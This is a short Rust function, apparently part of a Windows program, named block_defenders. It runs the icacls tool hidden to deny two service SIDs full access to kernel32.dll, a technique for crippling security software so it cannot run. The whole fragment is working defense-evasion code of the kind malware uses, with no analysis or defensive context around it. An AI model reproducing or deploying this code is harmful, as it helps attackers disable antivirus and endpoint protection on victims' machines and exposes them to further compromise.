pub fn block_defenders() -> bool {
    let sys = crate::utils::win32::get_system_dir();
    let target = format!("{}\\kernel32.dll", sys);

    let r1 = crate::utils::win32::run_hidden(
        "icacls",
        &[
            &target,
            "/deny",
            "*S-1-5-80-1913148863-3492339771-4165695562-2671085141-1654436584:(F)",
        ],
    );
    let r2 = crate::utils::win32::run_hidden(
        "icacls",
        &[
            &target,
            "/deny",
            "*S-1-5-80-2084257667-3367793223-3504259908-3677166136-3618498030:(F)",
        ],
    );
    r1.is_some() && r2.is_some()
}
